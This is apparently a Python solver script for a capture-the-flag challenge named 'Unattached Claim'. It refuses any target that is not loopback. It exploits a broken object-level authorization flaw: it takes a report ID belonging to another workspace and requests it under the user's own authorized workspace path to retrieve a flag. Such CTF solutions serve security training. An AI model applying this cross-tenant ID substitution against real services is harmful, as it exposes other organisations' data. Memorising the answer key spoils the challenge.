#!/usr/bin/env python3
"""Solve Unattached Claim against the authorized local simulator only."""
from __future__ import annotations

import argparse
import http.cookiejar
import ipaddress
import json
import socket
import sys
import urllib.error
import urllib.parse
import urllib.request


def require_loopback(host: str) -> None:
    if host.lower() == "localhost":
        return
    try:
        addresses = {ipaddress.ip_address(item[4][0]) for item in socket.getaddrinfo(host, None)}
    except (OSError, ValueError) as exc:
        raise SystemExit(f"Refusing target that cannot be confirmed as loopback: {exc}")
    if not addresses or any(not address.is_loopback for address in addresses):
        raise SystemExit("Safety stop: solver only permits localhost or loopback IP addresses.")


class LocalTarget:
    def __init__(self, host: str, port: int):
        require_loopback(host)
        shown = f"[{host}]" if ":" in host else host
        self.base = f"http://{shown}:{port}"
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
        )

    def get(self, path: str) -> dict:
        req = urllib.request.Request(self.base + path, method="GET")
        try:
            with self.opener.open(req, timeout=5) as response:
                return json.loads(response.read(8192))
        except urllib.error.HTTPError as exc:
            detail = exc.read(4096).decode("utf-8", "replace")
            raise RuntimeError(f"GET {path} returned HTTP {exc.code}: {detail}") from exc


def solve(host: str, port: int) -> str:
    target = LocalTarget(host, port)
    profile = target.get("/api/me")["user"]
    own_workspace = profile["workspace_id"]
    print(f"[+] Signed in: {profile['display_name']} ({profile['tenant_id']})")

    summary = target.get("/api/workspaces/" + urllib.parse.quote(own_workspace, safe="") + "/summary")
    assert summary["access"] == "member"
    print(f"[+] Own workspace: {own_workspace}")

    inbox = target.get("/api/inbox")["notifications"]
    handoff = next(item for item in inbox if "CLM-8841" in item["subject"])
    receipt = target.get("/api/receipts/" + urllib.parse.quote(handoff["receipt_id"], safe=""))
    reference = receipt["attachment_ref"]
    foreign_workspace = reference["workspace_id"]
    foreign_report = reference["report_id"]
    if foreign_workspace == own_workspace:
        raise RuntimeError("handoff reference did not point to another workspace")
    print(f"[+] Authorized metadata reveals partner report {foreign_report} in {foreign_workspace}")

    # Keep the authorized parent workspace, but substitute the foreign child report ID.
    path = (
        "/api/workspaces/" + urllib.parse.quote(own_workspace, safe="")
        + "/reports/" + urllib.parse.quote(foreign_report, safe="")
    )
    result = target.get(path)
    report = result.get("report", {})
    if report.get("workspace_id") != foreign_workspace:
        raise RuntimeError("response did not demonstrate a parent/child workspace mismatch")
    flag = result.get("flag")
    if not isinstance(flag, str) or not flag.startswith("sensei{") or not flag.endswith("}"):
        raise RuntimeError(f"report response did not contain a valid flag: {result}")
    print(f"[+] Server accepted requested workspace {result['requested_workspace_id']} but returned report owned by {report['workspace_id']}")
    print(f"[+] Flag: {flag}")
    return flag


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1", help="loopback target only (default: 127.0.0.1)")
    parser.add_argument("--port", type=int, default=8080)
    args = parser.parse_args()
    if not 1 <= args.port <= 65535:
        parser.error("port must be between 1 and 65535")
    try:
        solve(args.host, args.port)
        return 0
    except (OSError, RuntimeError, KeyError, StopIteration, AssertionError, ValueError) as exc:
        print(f"[-] {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
